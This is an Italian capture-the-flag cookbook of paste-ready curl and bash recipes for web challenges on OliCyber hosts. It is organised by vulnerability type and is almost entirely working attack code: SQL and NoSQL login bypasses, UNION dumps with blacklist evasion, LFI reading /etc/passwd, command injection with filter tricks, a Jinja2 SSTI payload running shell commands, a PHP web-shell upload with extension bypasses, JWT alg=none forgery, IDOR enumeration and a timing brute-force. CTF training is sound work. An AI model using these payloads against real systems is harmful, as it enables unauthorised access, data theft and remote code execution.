# Ricettario Web — copia & incolla (CySec P1)

**Come si usa.** Tu sei il solver: imposti l'URL una volta, poi per ogni tipologia **incolli il
blocco** nel terminale. Se compare `flag{...}` hai finito; altrimenti passa alla tipologia dopo.
I blocchi sono generici: dove serve, in cima c'è una variabile `# <-- adatta` (endpoint o nome di
un parametro) da cambiare in base a quello che vedi.

```bash
U=http://SLUG.challs.olicyber.it      # <-- metti lo slug della challenge (senza / finale)
```

Ogni blocco termina con `grep -aoE 'flag\{[^}]*\}'`: se non stampa nulla, quella tipologia non è
(o va adattata). `-s` silenzia, `-k` ignora TLS, `-i` include gli header.

---

## 0. Triage — da dove parto (incolla sempre questo per primo)

```bash
# 1) header + corpo della home   2) sorgente/backup   3) file nascosti  -> cerca subito la flag
{ curl -sik "$U/";
  for p in '?source' '?s' '?source=1' 'index.phps' 'index.php.bak' 'index.php~' \
           'robots.txt' 'sitemap.xml' '.git/HEAD' 'flag' 'flag.txt' 'backup.zip'; do
    echo "== /$p =="; curl -sk "$U/$p"; echo; done; } | tee /tmp/triage.txt | grep -aoE 'flag\{[^}]*\}'
# metodi HTTP ammessi (a volte la flag è dietro un metodo strano)
curl -sik -X OPTIONS "$U/" | grep -i '^allow'
# guarda cosa c'è: form, parametri, cookie, commenti
grep -aoiE "set-cookie:[^;]*|<form[^>]*>|name=\"[a-z_]+\"|action=\"[^\"]*\"|<!--.*-->" /tmp/triage.txt | sort -u
```
Letto questo, scegli la tipologia:

| Visto nel triage | Vai a |
|---|---|
| flag/indizio negli header, metodo strano | §1 |
| `Set-Cookie` (ruolo, numero, base64) | §2 |
| form di login | §3 |
| `UNION`/errore SQL / dump | §4 |
| campi `hidden` prezzo/ruolo | §5 |
| parametro che sembra un file | §6 |
| parametro che finisce in shell | §7 |
| `{{...}}` riflesso / template | §8 |
| form di upload | §9 |
| `/api/...` o `?id=`/`?token=` | §10 |
| `.git/HEAD` risponde | §11 |
| `eyJ...` (JWT) o cookie `--<hmac>` | §12 |
| risposta più lenta coi caratteri giusti | §13 |

---

## 1. Info nascosta (header / sorgente / robots / metodi)

**Quando:** flag o indizi fuori dalla pagina visibile.
```bash
curl -sik "$U/" | grep -aoE 'flag\{[^}]*\}'                 # negli header
for m in FLAG DEBUG PUT OPTIONS TRACE; do curl -sik -X $m "$U/"; done | grep -aoE 'flag\{[^}]*\}'
curl -sik "$U/robots.txt"; curl -sk "$U/?source"; curl -sk "$U/?s"   # path/sorgente nascosti
```

## 2. Cookie / sessione

**Quando:** c'è un `Set-Cookie` con ruolo, un numero o del base64.
```bash
curl -sik "$U/" | grep -i set-cookie                        # che cookie c'è
# prova valori comuni su nomi comuni di cookie
for n in role admin is_admin user cookies session account premium level auth; do
  for v in admin true 1 0 999999 99999999; do
    curl -sk -H "Cookie: $n=$v" "$U/"; done; done | grep -aoE 'flag\{[^}]*\}'
```
Se il cookie è **base64 di un JSON** (es. `eyJ...` che decodifica in `{"user":"..","admin":false}`):
```bash
C='IL_COOKIE'                                               # <-- il valore attuale
echo "$C" | base64 -d; echo                                 # guarda il JSON
NEW=$(echo -n '{"admin":true}' | base64 -w0)                # manometti e ricodifica
curl -sk -H "Cookie: session=$NEW" "$U/" | grep -aoE 'flag\{[^}]*\}'   # <-- adatta nome cookie/campo
```

## 3. Login bypass (SQLi / type juggle / NoSQL / magic hash)

**Quando:** c'è un form di login.
```bash
L="$U/"                                                     # <-- endpoint del login (es. / , /login.php)
# SQLi: salta il controllo password
for p in "admin'-- -" "admin'#" "' OR '1'='1'-- -" "' OR 1=1-- -" "admin') -- -"; do
  curl -sk --data-urlencode "username=$p" --data "password=x" "$L"; done | grep -aoE 'flag\{[^}]*\}'
# type juggle PHP (campo come array)
curl -sk --data 'username=admin&password[]=' "$L" | grep -aoE 'flag\{[^}]*\}'
# NoSQL (Mongo)
curl -sk -H 'Content-Type: application/json' \
  --data '{"username":{"$ne":null},"password":{"$ne":null}}' "$L" | grep -aoE 'flag\{[^}]*\}'
```
**Magic hash** (il sorgente mostra `md5($x)==` loose): usa un input il cui md5 inizia per `0e`:
```bash
curl -sk --data-urlencode "password=240610708" "$L" | grep -aoE 'flag\{[^}]*\}'   # md5 = 0e462...
```

## 4. SQLi: estrarre dati (UNION) + bypass blacklist

**Quando:** un parametro entra in una query e puoi leggere l'output.
```bash
P=id                                                        # <-- parametro iniettabile
# trova il numero di colonne (ferma quando dà errore)
for n in 1 2 3 4 5; do curl -sk "$U/?$P=1 ORDER BY $n-- -" | grep -qi error && { echo "col < $n"; break; }; done
# dump schema e dati (adatta il numero di colonne, es. 3, e TAB/COL trovati)
curl -sk "$U/?$P=0 UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables-- -"
curl -sk "$U/?$P=0 UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='TAB'-- -"
curl -sk "$U/?$P=0 UNION SELECT 1,COL,3 FROM TAB-- -" | grep -aoE 'flag\{[^}]*\}'
```
**Blacklist** che toglie `UNION/SELECT/FROM` una volta sola → **annida** le parole:
`UNUNIONION`, `SELSELECTECT`, `FRFROMOM` (anche dentro i nomi di tabella/colonna).

## 5. Tampering (prezzo / ruolo / campi hidden)

**Quando:** un form ha campi `hidden` (prezzo, id, ruolo) o un "compra".
```bash
A="$U/buy.php"                                              # <-- action del form (dal triage)
for f in 'costo=0' 'price=0' 'prezzo=0' 'amount=0' 'admin=1' 'role=admin' 'saldo=999999' 'is_admin=true'; do
  curl -sk --data "id=2&$f" "$A"; done | grep -aoE 'flag\{[^}]*\}'   # <-- adatta id/nome campo
```

## 6. LFI / lettura file

**Quando:** un parametro contiene un nome di file / pagina.
```bash
P=page                                                      # <-- parametro file (page, file, f, lang...)
for v in 'php://filter/convert.base64-encode/resource=index.php' \
         '../../../../etc/passwd' '/flag' '/flag.txt' '....//....//....//etc/passwd'; do
  echo "== $v =="; curl -sk "$U/?$P=$v"; echo; done | grep -aiE 'flag\{|root:.*:0:0'
# l'output di php://filter è base64:  echo 'LA_STRINGA' | base64 -d   (leggi dove sta la flag)
```

## 7. Command injection

**Quando:** un parametro finisce in un comando di sistema (ping, dns, convert...).
```bash
P=host                                                      # <-- parametro vulnerabile
for s in ';cat /flag*' '|cat /flag*' '$(cat /flag*)' '`cat /flag*`' $'\ncat /flag*'; do
  curl -sk --data-urlencode "$P=127.0.0.1$s" "$U/"; done | grep -aoE 'flag\{[^}]*\}'
```
Se ci sono **filtri**: spazio → `${IFS}` o `%09` (TAB); parola vietata (`flag`) → `fl'a'g`;
trova il file → `find${IFS}/${IFS}-iname${IFS}'fl*g*'`.

## 8. SSTI (template injection)

**Quando:** quello che scrivi viene "calcolato" (es. `{{7*7}}` → `49`).
```bash
P=name                                                      # <-- parametro riflesso
curl -sk --data-urlencode "$P={{7*7}}" "$U/" | grep -q 49 && echo "SSTI Jinja2"
curl -sk --data-urlencode "$P={{cycler.__init__.__globals__.os.popen('cat /flag*').read()}}" "$U/" \
  | grep -aoE 'flag\{[^}]*\}'
# altri motori:  {{7*7}}  ${7*7}  <%= 7*7 %>  #{7*7}
```

## 9. Upload → web shell (RCE)

**Quando:** puoi caricare un file.
```bash
F="$U/"                                                     # <-- action del form di upload
echo '<?php system($_GET["c"]);?>' > /tmp/s.php
printf 'GIF89a;\n<?php system($_GET["c"]);?>' > /tmp/s.gif.php   # se filtra: magic bytes + doppia estensione
for up in '/tmp/s.php;type=image/png' '/tmp/s.gif.php;type=image/gif'; do
  curl -sik -F "file=@$up" "$F" | grep -aioE '/[a-z0-9_./-]*uploads?/[a-z0-9_./-]+\.ph[a-z0-9]*'; done
# apri il path che torna qui sopra ed esegui:
# curl -sk "$U/uploads/<path>/s.php?c=cat+/flag*" | grep -aoE 'flag\{[^}]*\}'
```

## 10. IDOR / token prevedibile (API)

**Quando:** URL tipo `/api/.../<id>` o un `?token=`.
```bash
for i in $(seq 0 30); do curl -sk "$U/api/note/$i"; curl -sk "$U/api/user/$i"; done | grep -aoE 'flag\{[^}]*\}'
# token = base64 di un dato noto? rigenera per 'admin' e vai diretto:
T=$(echo -n admin | base64); curl -sk "$U/change-password.php?token=$T" | grep -aoE 'flag\{[^}]*\}'  # <-- adatta
```

## 11. .git esposto

**Quando:** `curl "$U/.git/HEAD"` risponde `ref: ...`.
```bash
rm -rf /tmp/g && git clone "$U/.git" /tmp/g 2>/dev/null && grep -raoE 'flag\{[^}]*\}' /tmp/g
# se il clone non va (no listing): prendi gli hash dei commit e leggili
curl -sk "$U/.git/logs/HEAD"
```

## 12. JWT / cookie firmato

**Quando:** token `eyJ...` (JWT) o cookie con `--<hmac>` (Rack) / `.` (Flask).
```bash
# JWT alg=none (firma vuota), payload con admin=true
H=$(echo -n '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
B=$(echo -n '{"admin":true,"user":"admin"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -sk -H "Authorization: Bearer $H.$B." "$U/" | grep -aoE 'flag\{[^}]*\}'
# secret debole:  jwt_tool -C -d /usr/share/dict/words <token>  (poi rifirma con admin=true)
# Flask:  flask-unsign --unsign --wordlist ... ; poi --sign --cookie "{'admin':True}" --secret <trovato>
```

## 13. Timing (confronto char-by-char)

**Quando:** la risposta è più lenta quando indovini un carattere.
```bash
P=flag; K='flag{'                                           # <-- parametro e prefisso noto
for pos in $(seq 1 40); do best=''; bt=0
  for c in {a..z} {0..9} _ '}'; do
    t=$( { /usr/bin/time -p curl -so /dev/null --data-urlencode "$P=$K$c" "$U/"; } 2>&1 | awk '/real/{print $2}')
    awk "BEGIN{exit !($t>$bt)}" && { bt=$t; best=$c; }; done
  K="$K$best"; echo "$K"; [ "$best" = '}' ] && break; done
```

---

## Casi che non sono un singolo paste (procedura breve)

- **Crypto lato client** (chiave/AES nel JS): apri la console (F12) e chiama la funzione della
  pagina, oppure `echo 'U2FsdGVk...' | openssl enc -aes-256-cbc -d -a -pass pass:CHIAVE -md md5`.
- **SSRF + proof-of-work**: risolvi la PoW (sha256 con N zeri), poi fai fetchare al server un
  URL interno (`http://127.0.0.1/…`, `file:///flag`).
- **Random/firma prevedibile**: se il seme è il tempo (`srand(time())`, `mt_rand`), riproduci la
  sequenza con lo stesso seme e rigenera il token.
- **Stego** (flag in un'immagine): `strings img`, `exiftool img`, `binwalk -e img`, `zsteg img.png`.
- **Simon-says / protocollo**: fai *esattamente* ciò che dice la pagina (es. `curl --data 'gabibbo=angry' "$U/"`).
- **Download a catena**: segui il token "successivo" di ogni blocco a piena velocità con un loop.
